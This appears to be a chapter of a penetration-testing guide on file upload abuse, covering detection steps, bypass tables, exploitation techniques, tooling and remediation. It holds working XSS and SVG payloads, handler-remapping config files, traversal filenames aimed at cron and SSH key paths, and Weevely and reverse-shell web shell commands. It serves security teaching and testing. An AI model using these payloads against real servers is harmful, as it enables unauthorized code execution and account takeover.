# 11 — File Upload Abuse

> **Level:** Zero → Research · **Impact:** Stored XSS → web shell → RCE → server compromise · **CWE-434** · **OWASP A05:2021**

---

## TL;DR

A file upload feature crosses three trust boundaries at once: the **filename** becomes a server path, the **content** becomes a parser's input, and the **stored file** is later served back to users with a content type and security context. Upload abuse is not only "upload a webshell". It includes extension/handler confusion, content-type and magic-byte spoofing, path traversal in the filename, parser exploits (images, PDFs, office files), archive extraction bugs, and stored XSS through HTML/SVG. The minimal proof is a harmless marker file you can retrieve; the maximum impact is code execution or cross-user script execution.

---

## 1. First principles

### 1.1 The broken trust boundary

```php
move_uploaded_file($_FILES['file']['tmp_name'], "/var/www/uploads/" . $_FILES['file']['name']);
```

Two attacker-controlled strings cross into trusted contexts:

1. **`$_FILES['file']['name']`** is used as a **filesystem path**. It can contain `../`, `\`, an absolute path, a second extension, a null byte (historical), or CRLF.
2. **The bytes** are written inside the webroot and later handed to a web server, PHP-FPM, a browser, an image library, an office parser, or an antivirus scanner.

Whether the upload is dangerous depends on what the server **does with the stored file**:

| Sink after upload | Risk |
|---|---|
| Written under webroot, executed by handler | Web shell → RCE |
| Written under webroot, served as `text/html` or `image/svg+xml` | Stored XSS |
| Filename written into HTML/JSON/logs/emails | HTML injection, XSS, log injection |
| Passed to image/PDF/office/video parser | Parser exploit, SSRF, XXE, SSRF via delegates |
| Extracted as an archive | Zip Slip path traversal, overwrite |
| Stored in object storage with public ACL | Data exposure, defacement |
| Stored, retrieved by ID without authorization | IDOR / data leak |

### 1.2 Root causes

- **Extension blacklist** instead of a handler-aware allowlist; misses `.php5`, `.phtml`, `.phar`, case variants, trailing dots/spaces.
- **Content-Type only** validation: the `Content-Type` header in a multipart body is attacker-controlled.
- **Magic-byte only** validation: passes on any file starting with `GIF89a`; polyglots execute as PHP and validate as images.
- **Client-side validation**: `accept=".jpg"` and JS checks are not enforced server-side.
- **Filename trusted as-is**: path traversal, double extension, CRLF, Unicode.
- **Files stored in the webroot** under a handler-capable directory.
- **Handler configuration**: `AddType`/`.htaccess` honored, PHP `cgi.fix_pathinfo`, nginx path-info, Tomcat/IIS semicolon or path parameters.
- **Parser processing untrusted files** with a vulnerable library or dangerous delegate (`ImageMagick`, `Ghostscript`, `ffmpeg`, `LibreOffice`).
- **No authorization on retrieval**: uploaded private documents readable by ID or guessable path.
- **Server-side `Content-Type`/`Content-Disposition` set from the upload** or omitted entirely.

### 1.3 Variants map

| Variant | What happens | Typical where |
|---|---|---|
| **Unrestricted upload** | Any extension accepted, executed | Old CMS plugins, internal tools |
| **Extension/handler bypass** | Filter sees safe extension, server executes | Apache/nginx/IIS/PHP misconfig |
| **Content-type / magic-byte spoof** | Filter sees image, file is code | Avatar/resume/image upload |
| **Filename path traversal** | Write outside upload dir, overwrite files | `filename="../../x"` |
| **Parser abuse** | Image/PDF/office/video library exploited | Image resize, thumbnail, converter |
| **Archive abuse** | Zip Slip, symlink entries, XXE inside office | Import ZIP, DOCX/XLSX upload |
| **Stored XSS** | HTML/SVG served inline | Attachment, avatar, document preview |
| **CSV/formula injection** | Exported spreadsheet executes formula | CSV import → admin export |
| **Race / TOCTOU** | File valid at check time, executable at use time | Upload + rename races |
| **Access control / IDOR** | Private upload readable by URL or ID | KYC docs, resumes, tickets |
| **Cloud storage misconfig** | Public bucket/ACL, predictable keys | Direct-to-S3 uploads |
| **Client-side only filter** | JS checks extension, API accepts anything | Mobile/API clients bypass |

---

## 2. Where it lives

| Feature | Accepted types | Post-upload behavior | Notes |
|---|---|---|---|
| Avatar / profile picture | JPG, PNG, GIF, WEBP | Resize, store, serve | SVG often allowed → XSS |
| Attachments (tickets, chat, email) | Any | Store, serve inline | HTML/SVG → XSS; authz on download |
| Resume / CV upload | PDF, DOC, DOCX | Store; HR opens | XXE/parser; filename in email |
| Bulk import | CSV, XLSX, XML, JSON, ZIP | Parse, queue, extract | CSV injection, XXE, Zip Slip |
| Plugin / theme / module upload | ZIP | Extract to plugin dir | Zip Slip → RCE |
| Media library (CMS) | Images, video, docs | Resize/transcode, serve | Web shell, parser abuse |
| Document conversion | DOC, PDF, images | LibreOffice/Ghostscript/ImageMagick | Delegates, SSRF, RCE |
| E-signature / KYC documents | PDF | Store, preview | IDOR, preview XSS |
| Branding / logo / favicon | SVG, ICO | Serve from webroot | SVG XSS, HTML upload |
| Backup restore | ZIP, SQL, TAR | Extract/import | Zip Slip, overwrite |
| Log / report upload | TXT, CSV, JSON | Parse, display | Stored XSS, CSV injection |
| Direct-to-cloud upload | Presigned URL | PUT to bucket | Bucket policy, content-type, key traversal |

Frameworks and libraries: PHP `move_uploaded_file`, `$_FILES`, Symfony/Laravel upload validation, Java `MultipartFile`/Commons FileUpload, .NET `IFormFile`, Node `multer`/`formidable`/`busboy`, Python Flask `request.files`/Django `FileField`, Go `multipart.Reader`.

---

## 3. Detection ladder

### Level 0 — Recognize the surface

- `<input type="file">`, drag-and-drop zones, clipboard paste, crop dialogs, "import", "attach", "upload" buttons, base64 JSON fields, presigned URL endpoints.
- API routes: `/upload`, `/api/files`, `/attachments`, `/media`, `/import`, `/avatar`, `/v1/documents`, `/admin/plugins`.
- Client-side checks: `accept=".jpg,.png"`, JS `file.type` checks, size checks.
- Guess the destination: predictable `/uploads/`, `/files/`, `/media/`, `/static/`, `/assets/`, date-based folders (`/uploads/2026/12/`), UUID or hash names, CDN host, S3/GCS bucket URL.

### Level 1 — Upload a harmless marker and find it

Create a unique, inert file:

```bash
printf 'UPLOAD-MARKER-7f3a\n' > marker.txt
curl -sk -b "session=$TOKEN" -F "file=@marker.txt;type=text/plain" \
  "https://$TARGET/api/upload"
```

Find where it went:

- Response JSON (`url`, `path`, `filename`, `location`, `key`).
- `Location` header or `201 Created` body.
- Rendered page: `<img src>`, `<a href>`, preview iframe, avatar URL.
- Predictable directory: `https://$TARGET/uploads/marker.txt`, date folders, hashed name.
- Filename reflection in the response, HTML, email, or log.
- Bucket listing or signed URL in the page source.

Then check retrieval:

```bash
curl -skI "https://$TARGET/uploads/marker.txt"
# 200, Content-Type: text/plain, Content-Disposition: inline?
```

### Level 2 — Probe validation layers

- Rename the same bytes to `marker.php`, `marker.phtml`, `marker.jpg`, `marker.svg`, `marker.html`. Note which are accepted, renamed, rejected, or silently stored.
- Change only `Content-Type` in the multipart part (from `text/plain` to `image/jpeg`) with the same `.txt` bytes. Accepted → content-type validation only.
- Send a file starting with `GIF89a` followed by plain text (not a valid image). Accepted → magic-byte check only.
- Send a valid 1×1 PNG with trailing text. Accepted → normal image path; check whether bytes are re-encoded and whether trailing data survives.
- Bypass the browser: replay the request in Burp/curl with a different filename and `Content-Type`.

### Level 3 — Characterize storage and serving

- Is the stored filename **kept**, **randomized**, or **hashed**? Does the original extension survive?
- Is the file **outside the webroot**, on a separate domain, or behind `Content-Disposition: attachment`?
- Is it re-encoded (metadata stripped, EXIF removed)? Does the server fetch its own URL?
- What is the response `Content-Type` for `.html`, `.svg`, `.txt`, `.jpg`? `X-Content-Type-Options: nosniff` present?
- Does retrieval require authentication? Try logged out, another user, another tenant.
- Is a thumbnail/preview generated (image library, LibreOffice, Ghostscript, browser)?
- Is there an antivirus/EDR step? Does rejection happen before or after storage?

### Level 4 — Advanced and edge

- Handler configuration: Apache `AddType`, `.htaccess` override, nginx path-info, PHP `cgi.fix_pathinfo`, IIS semicolon, Tomcat path params.
- Filename quirks: trailing dots/spaces, case, double extension, `.php.jpg`, `%00`, CRLF, Unicode normalization, Windows ADS `::$DATA`, path traversal.
- Parser abuse: ImageMagick delegates, Ghostscript, ffmpeg protocols, office XXE, zip slip.
- Race conditions: upload valid file then swap/replace before validation or use.
- Stored XSS: SVG, HTML, markdown, spreadsheet formulas.

---

## 4. Exploitation ladder

### 4.1 Minimal proof (T1) — retrieval and exposure

- Upload `marker.txt`, confirm where it is stored and whether it needs authentication.
- Upload `marker.html` containing `UPLOAD-MARKER-7f3a` (no script) and request it. If it returns `200` with `Content-Type: text/html`, that is stored XSS risk; do not use script yet unless cross-user impact is authorized.
- Report: "Arbitrary file upload with attacker-controlled filename and inline serving; unauthenticated retrieval at predictable URL."

### 4.2 Stored XSS (T2) — HTML and SVG

HTML payload (`marker.html`):

```html
<h1>UPLOAD-MARKER-7f3a</h1>
<script>alert(document.domain)</script>
```

SVG payload (`marker.svg`):

```xml
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="50">
  <script>alert(document.domain)</script>
  <text x="10" y="30">marker</text>
</svg>
```

Conditions for impact: served inline (`Content-Type: image/svg+xml` or `text/html`), no `Content-Disposition: attachment`, no `nosniff`/sandbox, and the file URL is visited by a victim or admin (preview, avatar, document viewer). SVG loaded via `<img>` does not run script; direct navigation or `<object>`/`<iframe>` does.

### 4.3 Web shell concept (T2/T3)

Do not commit a raw PHP one-liner. Use built-in Kali webshells or generate an encoded payload at test time:

- **Built-in webshells**: `/usr/share/webshells/php/`, `/usr/share/webshells/jsp/`, `/usr/share/webshells/asp/` (e.g., `php-reverse-shell.php`, `simple-backdoor.php`, `cmd.jsp`, `cmd.asp`). Copy, set your `$LHOST`/`$LPORT`, upload.
- **Weevely**: `weevely generate <password> /tmp/shell.php` produces an obfuscated PHP shell; connect with `weevely http://$TARGET/uploads/shell.php <password>`.
- **Base64 generation**: encode a benign proof payload (`<?php echo 'UPLOAD_PROOF_7f3a'; ?>`), then `base64 -d payload.b64 > proof.php`. This proves **execution** without embedding a webshell literal in the repo.
- **JSP proof**: `<%@ page contentType="text/plain" %>PROOF <%= 6*7 %>` saved as `.jsp`.
- **ASPX proof**: `<%@ Page Language="C#" %>PROOF <%= 6*7 %>` saved as `.aspx`.
- **ColdFusion proof**: `<cfoutput>PROOF #6*7#</cfoutput>` saved as `.cfm`.

Confirm execution by requesting the URL and seeing `UPLOAD_PROOF_7f3a` / `42`. Only after a benign execution proof should you escalate to an interactive shell or reverse shell, and only with explicit authorization and cleanup.

### 4.4 Handler and configuration uploads (T2/T3)

When direct script extensions are blocked, upload a configuration file that changes how the server handles another extension:

```apache
# .htaccess (Apache with AllowOverride)
AddType application/x-httpd-php .jpg
AddHandler application/x-httpd-php .jpg
```

```xml
<!-- web.config (IIS) -->
<configuration><system.webServer><handlers accessPolicy="Read, Script">
  <add name="x" path="*.jpg" verb="*" type="System.Web.UI.PageHandlerFactory" />
</handlers></system.webServer></configuration>
```

```ini
; .user.ini (PHP-FPM / CGI)
auto_prepend_file = /var/www/uploads/header.jpg
```

`nginx.conf` is only usable if a path lets you overwrite an included config; normally it is not. Usually the technique is: upload a benign image containing PHP code, then `.htaccess` maps `.jpg` to the PHP handler. Check `AllowOverride` (Apache) and whether `.htaccess`/`.user.ini` are themselves accepted.

### 4.5 Filename injection and path traversal (T2/T3)

```text
filename="../../../../var/www/html/shell.php"
filename="..\\..\\..\\wwwroot\\shell.aspx"
filename="/etc/cron.d/job"
filename="../../../home/user/.ssh/authorized_keys"
filename="safe.jpg\x00.php"
```

Test with a harmless target first (a marker file in `/tmp` or a new filename), never overwrite production config. Also test:

- CRLF in filename: `name="report.txt\r\nX-Injected: 1.txt"` (header reflection/log injection).
- Double extension: `shell.php.jpg`, `shell.jpg.php`.
- Trailing dot/space (Windows): `shell.php.` / `shell.php `.
- Windows alternate data stream: `shell.php::$DATA`.
- Semicolon path parameters (IIS/Tomcat): `shell.asp;.jpg`, `shell.jsp/`.
- Unicode: `shell.php` with lookalike dots (e.g., `、`) that normalize later.

### 4.6 Parser abuse (T3/T4)

- **ImageMagick / ImageTragick (2016)**: MVG/MSL/SVG delegates could execute shell commands (`fill 'url(...)'`, `image over`). Modern ImageMagick disables some delegates via `policy.xml`, but PDF/Ghostscript coders often remain. Test in a lab with a crafted MVG/SVG, never on a shared production host.
- **Ghostscript**: `.ps`/`.eps` or embedded EPS in PDF processed by ImageMagick; history of `-dSAFER` escapes.
- **ffmpeg**: arbitrary input could use HLS/concat/concat demuxers to read local files or make HTTP requests (SSRF), and old builds had memory bugs. Upload a playlist referencing `http://$COLLAB/`.
- **Zip Slip**: ZIP entry names containing `../../` are extracted by naive code. Create in a lab: `zipinfo -1 evil.zip`, then upload.
- **XXE in office/SVG**: DOCX/XLSX are ZIP+XML; SVG is XML. External entities or external references (`http://$COLLAB`) appear when the parser resolves them.
- **Excel formulas / CSV injection**: a cell beginning with `=`, `+`, `-`, `@` is exported to Excel. Use `=1+1` or `=HYPERLINK(...)` only as an authorized proof; see [03-xss.md](03-xss.md) for context.
- **PDF**: embedded JavaScript, `/Launch` actions, `/URI` fetches by the viewer, server-side PDF renderers fetching remote resources.

### 4.7 Race conditions (T3)

Some apps store the file, then validate asynchronously, or validate one copy and use another:

- Upload a valid image, replace it with a script before the validation job runs.
- Compress-to-ZIP flows: upload 10 files, race to add one after validation.
- Rename/move operations between temp path and final path.
- See [20-race-conditions.md](20-race-conditions.md) for single-packet and TOCTOU methodology.

### 4.8 Access control on uploaded files (T2)

- Logged-out retrieval of attachments/resumes/KYC docs.
- Enumeration: sequential IDs, uploaded timestamps, original filenames.
- Another user's session can access the URL; tenant boundary missing.
- Direct bucket URL is public even though the app proxy requires auth.

---

## 5. Contexts and payloads

### 5.1 Extension matrix

| Stack | Executable extensions | Common alternates |
|---|---|---|
| PHP | `.php`, `.phtml`, `.php3`-`.php7`, `.phar`, `.pht`, `.phps`, `.inc` (with handler) | `.php.jpg` when `AddType` misconfigured; `.htaccess`/`.user.ini` |
| Java / Tomcat | `.jsp`, `.jspx`, `.jspf`, `.jsw`, `.jsv` | `.jsp;.jpg`, `.jsp/` path parameters |
| ASP.NET / IIS | `.asp`, `.aspx`, `.ashx`, `.asmx`, `.ascx`, `.cer`, `.asa` | `.asp;.jpg`, `.aspx::$DATA` |
| ColdFusion | `.cfm`, `.cfml`, `.cfc` | — |
| Python / Node | `.py`, `.pyc`, `.js` (only if executed by app) | Usually not directly executable |
| CGI / Perl | `.cgi`, `.pl` | Requires CGI handler |
| Generic web | `.html`, `.htm`, `.shtml`, `.shtm` | Stored XSS / SSI |
| Images | `.jpg`, `.jpeg`, `.png`, `.gif`, `.webp`, `.svg` | SVG → XSS; image parser bugs |

### 5.2 Extension bypass table

| Defense | What it checks | Bypass idea | Example |
|---|---|---|---|
| Blacklist `.php` | Exact last extension | Alternate PHP extensions, case, trailing char | `shell.phtml`, `shell.pHp`, `shell.php5`, `shell.php.`, `shell.php%00.jpg` |
| Whitelist `.jpg .png .gif` | Last extension | Double extension if Apache/nginx misconfigured | `shell.php.jpg`, `shell.jpg.php` |
| `pathinfo()` extension check | Last extension | Path info + handler config | `shell.jpg/.php` (nginx/PHP-FPM) |
| MIME check from header | `Content-Type` part | Spoof multipart header | `Content-Type: image/jpeg` with `.php` |
| Magic bytes check | First bytes | Prefix valid signature | `GIF89a` + payload (plain text or PHP) |
| `getimagesize()` / `exif_imagetype` | Valid image header | Polyglot image with code in comment/IDAT | `GIF89a...`; PHP in JPEG comment or PNG `IDAT` |
| Image re-encode | Rebuilds pixels | SVG not rasterized; parser CVE; metadata | Upload `.svg`; MSL/ImageTragick lab |
| Upload dir no-exec | Handler disabled in dir | `.htaccess`/`.user.ini`/`web.config`; move to another dir | `.htaccess` `AddType application/x-httpd-php .jpg` |
| Filename randomized | Loses original name | Extension retained; locate via response | `a1b2c3.php` |
| Extension rewritten to `.jpg` | Forces safe ext | LFI include; `AddType`; configuration | `?page=uploads/x.jpg` via include |
| Client-side `accept` | Browser only | Send raw HTTP request | `curl -F "file=@shell.php"` |

### 5.3 Polyglot and content tricks

- **GIF89a polyglot**: file begins `47 49 46 38 39 61` (`GIF89a`), then text/PHP. `getimagesize()` and `exif_imagetype()` may pass while the PHP handler executes the file.
- **JPEG comment**: valid JPEG with payload in `COM` segment or EXIF.
- **PNG IDAT**: payload in an ancillary or IDAT chunk; valid image decoders ignore or tolerate it.
- **Content-Type confusion**: multipart part header `Content-Type: image/png` is not validated against bytes.
- **SVG as image**: `<svg>` is XML and can carry `<script>`, `<foreignObject>`, XXE, and `<image href="http://...">` SSRF when rendered by the server.
- **Valid image + trailing payload**: some servers stream original bytes and keep trailing PHP; others re-encode and strip it. Check with `identify -verbose` and `binwalk`.

### 5.4 Filename and multipart payloads

```text
# Path traversal
filename="../../../../tmp/upload-proof.txt"
filename="..\\..\\..\\tmp\\upload-proof.txt"
filename="/tmp/upload-proof.txt"

# Extension confusion
filename="proof.php.jpg"
filename="proof.jpg.php"
filename="proof.pHp"
filename="proof.php5"
filename="proof.phtml"
filename="proof.phar"
filename="proof.php."
filename="proof.php::$DATA"
filename="proof.asp;.jpg"

# CRLF / header injection in filename
filename="proof.txt\r\nX-Forwarded-For: 127.0.0.1.txt"

# Legacy null byte (PHP < 5.3.4 era, some old filters)
filename="proof.php%00.jpg"
filename="proof.php\x00.jpg"
```

Multipart part syntax to change:

```http
Content-Disposition: form-data; name="file"; filename="proof.php"
Content-Type: image/jpeg

< bytes here >
```

### 5.5 SVG and HTML payloads

```xml
<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.domain)</script></svg>
```

```xml
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
  <image xlink:href="http://$COLLAB/svg-fetch-7f3a"/>
</svg>
```

A server-side SVG renderer may fetch `xlink:href` (SSRF), and an SVG opened directly in a browser runs script in the file's origin. See [06-ssrf.md](06-ssrf.md) and [07-xxe.md](07-xxe.md).

### 5.6 CSV / formula injection

```csv
name,value
"=1+1",marker
"=HYPERLINK(""http://$COLLAB/csv-7f3a"",""click"")",marker
```

The proof is a benign formula or a clickable link in an authorized test, not mass exfiltration.

---

## 6. Bypass matrix

| Defense | Blocks | Bypass idea | Example |
|---|---|---|---|
| Client-side `accept` | Browser picker only | Raw multipart request | `curl -F "file=@proof.php;type=image/jpeg"` |
| Extension blacklist | `.php` etc. | Alternate handler ext, case, trailing dot, `.phar` | `proof.phtml`, `proof.PHp`, `proof.php.`, `proof.phar` |
| Extension whitelist | Non-image | `.htaccess` / `.user.ini` / `web.config` | Upload handler config beside image |
| MIME header check | `Content-Type` field | Spoof part header; pair with valid ext | `filename="proof.php"; Content-Type: image/jpeg` |
| Magic-byte check | Non-images | Valid prefix + payload; polyglot | `GIF89a` + code |
| `getimagesize()` | Invalid images | GIF/JPEG/PNG polyglot or payload in comment | Valid 1×1 GIF + trailing code |
| Image re-encode | Payload in pixels | SVG upload; EXIF/ICC metadata; parser exploit | `.svg` served inline |
| Upload dir no-exec | Handler in upload dir | `.htaccess` `AddType`; `.user.ini` `auto_prepend_file` | Handler maps `.jpg` to PHP |
| Random filename | Guessing | URL returned in response; predictable folder; enumerate | Response `url` field |
| Filename sanitized | `../` in name | Double-encoded, backslash, absolute path, CRLF | `..\\..\\tmp\\x.txt` |
| Antivirus | Known webshell signatures | Benign proof first; obfuscated built-in shells (authorized only) | `weevely generate` |
| WAF multipart rules | Known filenames | Case, duplicate filename params, chunked transfer, boundary changes | Two `filename=` params |
| `Content-Disposition: attachment` | Inline XSS | Find another route serving inline; SVG preview; HTML in email | `/raw/`, `/preview`, CDN |

---

## 7. Blind / OOB / edge cases

### 7.1 Upload without a visible path

If the response does not reveal the URL: check page source, HTML `<img>`/`<a>`, email received by your own account, admin preview, CDN logs, S3 bucket listing, and predictable names. Upload a file, then run directory discovery against `/uploads/`, `/files/`, `/media/`, `/static/` with your filename in the wordlist.

### 7.2 Upload triggers an internal fetch or parser

Use `$COLLAB` inside SVG (`xlink:href`), DOCX relationships, XLSX external links, PDF `/URI`, ffmpeg HLS playlist, and markdown images to detect parser-side requests. This is blind SSRF through an upload.

### 7.3 Server-side preview and bot visits

Document/image previews may render in headless Chrome or be opened by an admin bot. That turns an HTML/SVG upload into stored XSS against the reviewer, and possibly CSRF/token theft. Keep the payload benign (`alert(document.domain)` in a lab) unless authorized.

### 7.4 Windows and IIS quirks

- Trailing dot or space stripped by Win32 → `shell.php.` becomes `shell.php`.
- NTFS alternate data streams: `shell.php::$DATA` is treated as `shell.php` by some handlers.
- `;` path parameters: `shell.asp;.jpg` — IIS parses only up to `;` for the handler.
- Backslash path separators.

### 7.5 nginx / PHP-FPM path info

With `cgi.fix_pathinfo=1` and a permissive `location ~ \.php`, a request like `/uploads/proof.jpg/.php` or `/uploads/proof.jpg/x.php` can execute `proof.jpg` as PHP. Test only in a lab and check the exact nginx location regex.

### 7.6 Tomcat / Java

- `/uploads/shell.jsp/` trailing slash path parameter.
- `/uploads/shell.jsp;.jpg` semicolon handling.
- Deployed WAR/exploded directory if the app extracts archives into `webapps/`.

### 7.7 Cloud object storage

- Presigned `PUT` with attacker-chosen key: `../` keys, overwriting other objects, content-type `text/html`.
- Public-read bucket ACL; bucket listing; predictable object URLs.
- CDN caching of the uploaded file; purge behavior after deletion.

### 7.8 TOCTOU

Temp upload → validate → move are separate steps. If validation is asynchronous or a file path is reused, race the validation. See [20-race-conditions.md](20-race-conditions.md).

---

## 8. Chains

| Primitive | Chain | Result |
|---|---|---|
| Upload PHP/JSP/ASPX handler | Direct request to uploaded file | RCE ([chains/05-upload-to-rce.md](../chains/05-upload-to-rce.md)) |
| Upload `.htaccess`/`.user.ini` | Re-map image extension to PHP | RCE ([chains/05-upload-to-rce.md](../chains/05-upload-to-rce.md)) |
| Upload HTML/SVG | Served inline to admin | Account takeover ([chains/02-xss-to-account-takeover.md](../chains/02-xss-to-account-takeover.md)) |
| Upload SVG/PDF/DOCX | XXE / SSRF from parser | File read/internal ([07-xxe.md](07-xxe.md), [06-ssrf.md](06-ssrf.md)) |
| Upload ZIP | Zip Slip overwrites config/plugins | RCE ([20-race-conditions.md](20-race-conditions.md) for races) |
| Upload as image, include via LFI | Extension bypass with file inclusion | RCE ([08-lfi-rfi-traversal.md](08-lfi-rfi-traversal.md)) |
| Upload image polyglot | Bypass `getimagesize` and execute | RCE ([chains/05-upload-to-rce.md](../chains/05-upload-to-rce.md)) |
| Upload private docs, IDOR | Read other users' uploads | Data breach ([13-access-control-idor.md](13-access-control-idor.md)) |
| Upload to public bucket | Serve phishing/XSS from trusted domain | Brand abuse |
| CSV upload → export | Formula executes on admin workstation | Client-side code execution |

---

## 9. Real-world patterns

1. **Avatar and profile-picture uploads** are the most common stored XSS vector through SVG; they are also frequently stored in a public upload directory with original names.
2. **CMS plugin/theme ZIP upload** usually extracts archives — Zip Slip, arbitrary file write, and direct plugin execution are the standard paths to RCE.
3. **Resume and document portals** accept PDF/DOC/DOCX and open them in admin previews; uploaded HTML/PDF can carry scripts or SSRF references.
4. **Import features (CSV/XLSX/XML)** parse attacker files in the backend; XXE, CSV injection, and formula injection show up there.
5. **Image processors** (ImageMagick, GraphicsMagick, thumbnailers, ffmpeg) are a recurring RCE source, especially when policy files are not locked down.
6. **Permissive handler configs** are still common: Apache `AllowOverride All` in upload dirs, nginx `location` regex catching all `.php`, `cgi.fix_pathinfo=1`.
7. **Cloud storage** shifts the bug from server execution to bucket ACL, key naming, and content-type: direct-to-S3 upload with a crafted `Content-Type: text/html` gives stored XSS on the bucket domain.
8. **Admin previews** (headless browser screenshots of uploaded files, HTML attachments) turn a file upload into stored XSS with admin privileges.
9. **Antivirus/EDR** catches obvious shells but not benign markers, polyglots, or parser exploits; if you hit AV, stop and report rather than iterating on evasion.

---

## 10. Tooling and automation

### 10.1 Manual

```bash
# Upload with a chosen filename and content type
curl -sk -b "session=$TOKEN" \
  -F 'file=@marker.php;filename=marker.php;type=image/jpeg' \
  "https://$TARGET/api/upload"

# Verify what is stored and how it is served
curl -skI "https://$TARGET/uploads/marker.php"
curl -sk "https://$TARGET/uploads/marker.php" | head

# Multipart with a traversal filename (Burp/raw or curl --form-string for name tricks)
curl -sk -F 'file=@marker.txt;filename=../../tmp/upload-proof.txt' \
  "https://$TARGET/api/upload"
```

Burp Suite: Repeater for multipart edits (filename, `Content-Type`, duplicate params), Intruder for extension fuzzing, Collaborator for parser/SSRF callbacks.

### 10.2 Discovery and fingerprinting

```bash
# Find upload directories and stored files
ffuf -u "https://$TARGET/uploads/FUZZ" -w $WORDLIST -mc 200,403 -rate 20
gobuster dir -u "https://$TARGET/uploads/" -w $WORDLIST -t 10

# Identify image/archive structure
file marker.jpg
identify -verbose marker.jpg | head -40
zipinfo -1 archive.zip
exiftool marker.jpg
binwalk marker.jpg
```

### 10.3 Upload-specific tools

```bash
# Fuxploider: test upload validation bypasses (authorized targets)
python3 fuxploider.py --url "https://$TARGET/upload" --notify

# Weevely: generate an obfuscated PHP shell and connect
weevely generate <password> /tmp/shell.php
weevely "https://$TARGET/uploads/shell.php" <password>

# Built-in webshells shipped with Kali
ls /usr/share/webshells/php /usr/share/webshells/jsp /usr/share/webshells/asp
```

`php_filter_chain_generator` is useful when an upload is paired with LFI (include the uploaded file or read source); it generates `php://filter` chains for source disclosure. See [08-lfi-rfi-traversal.md](08-lfi-rfi-traversal.md).

Custom Python multipart helper for raw requests:

```python
import requests

url = "https://$TARGET/api/upload"
files = {"file": ("proof.php", b"UPLOAD_PROOF_7f3a", "image/jpeg")}
r = requests.post(url, files=files, headers={"Cookie": "session=$TOKEN"}, timeout=10)
print(r.status_code, r.text[:400])
```

---

## 11. Remediation

### 11.1 Root cause

1. **Do not execute user uploads.** Store files outside the webroot or in object storage; serve through an application download endpoint, not a filesystem path.
2. **Generate new names**: ignore the client filename for storage; use a UUID plus an allowlisted extension derived from a server-side content check; keep the original name only as metadata, escaped on display.
3. **Allowlist content, not names**: validate by extension allowlist **and** server-side content inspection (magic bytes, image dimensions, parser round-trip). Reject unknown/ambiguous formats (SVG unless truly needed).
4. **Re-encode images** with a safe library and strip metadata/EXIF; never pass user files to ImageMagick/Ghostscript/ffmpeg with default delegates.
5. **Disable handlers in upload directories**: `php_admin_flag engine off`, `RemoveHandler`, nginx `location ^~ /uploads/ { return 403; }` for script extensions, `AllowOverride None`, `cgi.fix_pathinfo=0`.
6. **Serve safely**: `Content-Disposition: attachment` for user content; `X-Content-Type-Options: nosniff`; a separate cookie-less domain for user content; `Content-Security-Policy: sandbox` on the download origin if inline preview is needed.
7. **Authorize retrieval**: every download checks ownership/tenant/role; do not expose sequential IDs or public bucket URLs.
8. **Limit and isolate**: size limits, file count limits, archive expansion limits, separate processing workers/containers with no cloud role and restricted egress.

### 11.2 Implementation sketch

```python
import os, uuid, imghdr
from flask import request, abort

ALLOWED = {"jpeg": ".jpg", "png": ".png", "gif": ".gif"}
UPLOAD_DIR = "/srv/uploads"   # outside webroot

def safe_store(fs):
    data = fs.read(5 * 1024 * 1024 + 1)
    if len(data) > 5 * 1024 * 1024:
        abort(413)
    kind = imghdr.what(None, data)
    if kind not in ALLOWED:
        abort(400)
    name = uuid.uuid4().hex + ALLOWED[kind]
    path = os.path.join(UPLOAD_DIR, name)
    with open(path, "wb") as f:
        f.write(data)
    return name
```

Defense in depth:

- Antivirus/CDR (content disarm and reconstruction) for documents; quarantine before publication.
- WAF rules for double extensions, null bytes, handler config files (`.htaccess`, `.user.ini`, `web.config`) — a speed bump, not a fix.
- Parse documents in a sandboxed converter with no network, read-only filesystem, CPU/memory/time limits.
- For archives, reject absolute paths, `..` segments, symlinks, and device entries before extraction.
- Log and alert uploads of executable extensions and handler config files.
- For CSV exports, prefix cells starting with `= + - @` with `'` and warn users; do not open untrusted CSV in Excel.
- Dependency scanning and patching for image/document libraries; lock down ImageMagick `policy.xml` (disable `URL`, `HTTPS`, `EPHEMERAL`, `MSL`, `MVG`, `PS` as needed).

---

## 12. Checklist

- [ ] Enumerated every upload surface (web form, API, base64 JSON, presigned URL, import)
- [ ] Uploaded a unique marker and located it (response, page, predictable path)
- [ ] Tested retrieval logged out and as another user/tenant
- [ ] Tested extension allowlist/blacklist bypasses (alternate ext, case, trailing dot, double extension, `.phar`)
- [ ] Tested `Content-Type` spoofing and magic-byte prefixing
- [ ] Tested SVG/HTML inline serving and `Content-Disposition`/`nosniff`
- [ ] Tested filename path traversal and CRLF safely (marker target only)
- [ ] Checked handler configs (`.htaccess`, `.user.ini`, `web.config`) acceptance
- [ ] Checked parser behaviour (image, PDF, office, archive) with `$COLLAB` callbacks
- [ ] Checked server-specific path info / semicolon quirks in a lab
- [ ] Confirmed benign code execution proof only if authorized; cleaned up uploaded files
- [ ] Checked CSV/formula injection on export flows
- [ ] Tested race conditions and archive extraction limits
- [ ] Reported root cause (storage path, naming, validation layer, handler config) with fix

---

## 13. Labs and references

- **PortSwigger Web Security Academy** — file upload labs: remote code execution via web shell upload, content-type restriction bypass, blacklist bypass, polyglot, upload + LFI.
- **DVWA** — File Upload module (low/medium/high/impossible).
- **OWASP Juice Shop**, **bWAPP**, **WebGoat**, **HackTheBox** upload challenges, **TryHackMe** file upload rooms.
- **OWASP**: File Upload Cheat Sheet, Unrestricted File Upload, WSTG-BUSL-08, ASVS V12.
- **ImageTragick** (2016) public disclosure and ImageMagick `policy.xml` documentation.
- **Zip Slip** research (Snyk, 2018) and archive extraction guidance.
- **Weevely**, **Fuxploider**, **Gopherus** (for FastCGI/Redis chains), **exiftool**, **binwalk** documentation.
- **PortSwigger Research**: web shell upload and parser-differential write-ups; "Top 10 web hacking techniques" file upload entries.

**Next:** [12 Insecure deserialization](12-deserialization.md) · [Chains: upload → RCE](../chains/05-upload-to-rce.md) · [LFI/RFI/traversal](08-lfi-rfi-traversal.md) · [Labs](../labs.md)
